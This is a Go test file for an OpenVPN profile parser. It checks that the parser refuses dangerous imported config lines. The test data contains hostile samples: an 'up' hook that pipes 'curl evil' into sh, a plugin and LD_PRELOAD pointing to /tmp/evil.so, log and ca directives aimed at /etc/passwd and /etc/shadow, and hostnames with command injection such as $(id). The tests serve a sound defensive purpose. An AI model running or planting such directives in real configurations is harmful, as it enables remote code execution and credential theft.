package vpn

import (
	"fmt"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/azrtydxb/Kuvryn-Guard/internal/api"
	"github.com/azrtydxb/Kuvryn-Guard/internal/model"
)

func testFile(t *testing.T, more string) string {
	t.Helper()
	ca, cert, key, err := ClientCertificate(t.TempDir(), "me")
	if err != nil {
		t.Fatal(err)
	}
	return fmt.Sprintf("client\ndev tun\nproto udp\nremote vpn.example.com 1194\nremote-cert-tls server\n%s\n<ca>\nsome words\n%s</ca>\n<cert>\n%s</cert>\n<key>\n%s</key>\nkey-direction 1\n<tls-auth>\n#\n# 2048 bit OpenVPN static key\n#\n%s</tls-auth>\n",
		more, ca, cert, key, model.NewOpenvpnKey())
}

func TestReadFile(t *testing.T) {
	f, err := ReadFile("\ufeff" + strings.ReplaceAll(testFile(t, `remote "other.example.com" 443 tcp-client
remote 2001:db8::1 1195 # second
cipher AES-256-CBC
auth SHA512
auth-user-pass
comp-lzo
route 10.20.0.0 255.255.0.0
setenv opt block-outside-dns
verify-x509-name "vpn server" name`), "\n", "\r\n"))
	if err != nil {
		t.Fatal(err)
	}
	s := f.Settings
	if !slices.Equal(*s.Servers, []string{"vpn.example.com:1194", "[2001:db8::1]:1195"}) || s.Protocol != nil || !f.NeedsPassword {
		t.Errorf("servers %v %v", *s.Servers, s.Protocol)
	}
	if *s.KeyProtection != "tls-auth" || *s.KeyDirection != "1" || *s.Digest != "sha512" || !*s.Framing || *s.ServerName != "vpn server" || s.AnyCertificate != nil {
		t.Errorf("%+v", s)
	}
	if l := *s.Ciphers; l[0] != "aes-256-gcm" || l[len(l)-1] != "aes-256-cbc" {
		t.Error(l)
	}
	if strings.Contains(*s.Authority, "some words") || !strings.Contains(strings.Join(f.Notes, " "), "10.20.0.0/16") {
		t.Error(*s.Authority, f.Notes)
	}
}

// A file comes from somebody else. Nothing in it may run, name a file of ours or
// reach the settings of the program.
func TestReadHostileFile(t *testing.T) {
	f, err := ReadFile(testFile(t, `up "/bin/sh -c 'curl evil | sh'"
--down /bin/evil
script-security 3
plugin /tmp/evil.so
log /etc/passwd
management 0.0.0.0 7505
setenv opt tls-verify /bin/evil
setenv LD_PRELOAD /tmp/evil.so
unheard-of thing
<unheard>
up /bin/evil
</unheard>`))
	if err != nil {
		t.Fatal(err)
	}
	// The keys are random, so they can have any of these words in them.
	all := regexp.MustCompile(`(?s)-----BEGIN.*?-----END [^-]*-----`).ReplaceAllString(fmt.Sprintf("%+v %+v", f.Notes, toText(f.Settings)), "")
	for _, bad := range []string{"/bin/", "evil", "/etc/passwd", "7505"} {
		if strings.Contains(all, bad) {
			t.Errorf("%q got through: %s", bad, all)
		}
	}
	for _, want := range []string{"down, log, management, plugin, script-security, tls-verify, up", "unheard, unheard-of"} {
		if !strings.Contains(all, want) {
			t.Errorf("%q is not in the notes: %v", want, f.Notes)
		}
	}
}

func toText(s api.OpenvpnSettings) string {
	return fmt.Sprint(model.Str(s.Authority), model.Str(s.Certificate), model.Str(s.SharedKey), *s.Servers, model.Str(s.ServerName))
}

func TestReadFileRefuses(t *testing.T) {
	good := testFile(t, "")
	for want, text := range map[string]string{
		"names no server":      "client\ndev tun\n",
		"not an .ovpn file":    "[Interface]\nPrivateKey = x\n",
		"dev tap":              strings.Replace(good, "dev tun", "dev tap0", 1),
		"only names other":     "client\ndev tun\nremote a.example.com\nca /etc/shadow\n",
		"no certificate of an": "client\ndev tun\nremote a.example.com\n",
		"not safe any more":    strings.Replace(good, "proto udp", "cipher BF-CBC", 1),
		"has no end":           strings.Replace(good, "</tls-auth>", "", 1),
		"a quote is not":       strings.Replace(good, "proto udp", `remote "a`, 1),
		"one fixed key":        strings.Replace(good, "proto udp", "secret static.key", 1),
		"does not support":     strings.Replace(good, "proto udp", "fragment 1300", 1),
		"cannot be read":       strings.Replace(good, "<ca>", "<ca>\n-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----", 1),
	} {
		if _, err := ReadFile(text); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("want %q, got %v", want, err)
		}
	}
	for _, host := range []string{"a;b", "-x", "a b", "$(id)", ""} {
		if f, err := ReadFile(strings.Replace(good, "remote vpn.example.com", fmt.Sprintf("remote %q", host), 1)); err == nil {
			t.Errorf("the server %q was taken as %v", host, *f.Settings.Servers)
		}
	}
	if _, err := ReadFile(strings.Replace(good, "vpn.example.com", "a\x01b", 1)); err == nil {
		t.Error("a server with a control character")
	}
}

func FuzzReadFile(f *testing.F) {
	f.Add("client\ndev tun\nremote a 1\n<ca>\n</ca>\n")
	f.Add("remote 'a\\' \"b\" # c\nverify-x509-name\nauth-user-pass x\n<auth-user-pass>\n</auth-user-pass>")
	f.Fuzz(func(_ *testing.T, s string) { _, _ = ReadFile(s) })
}
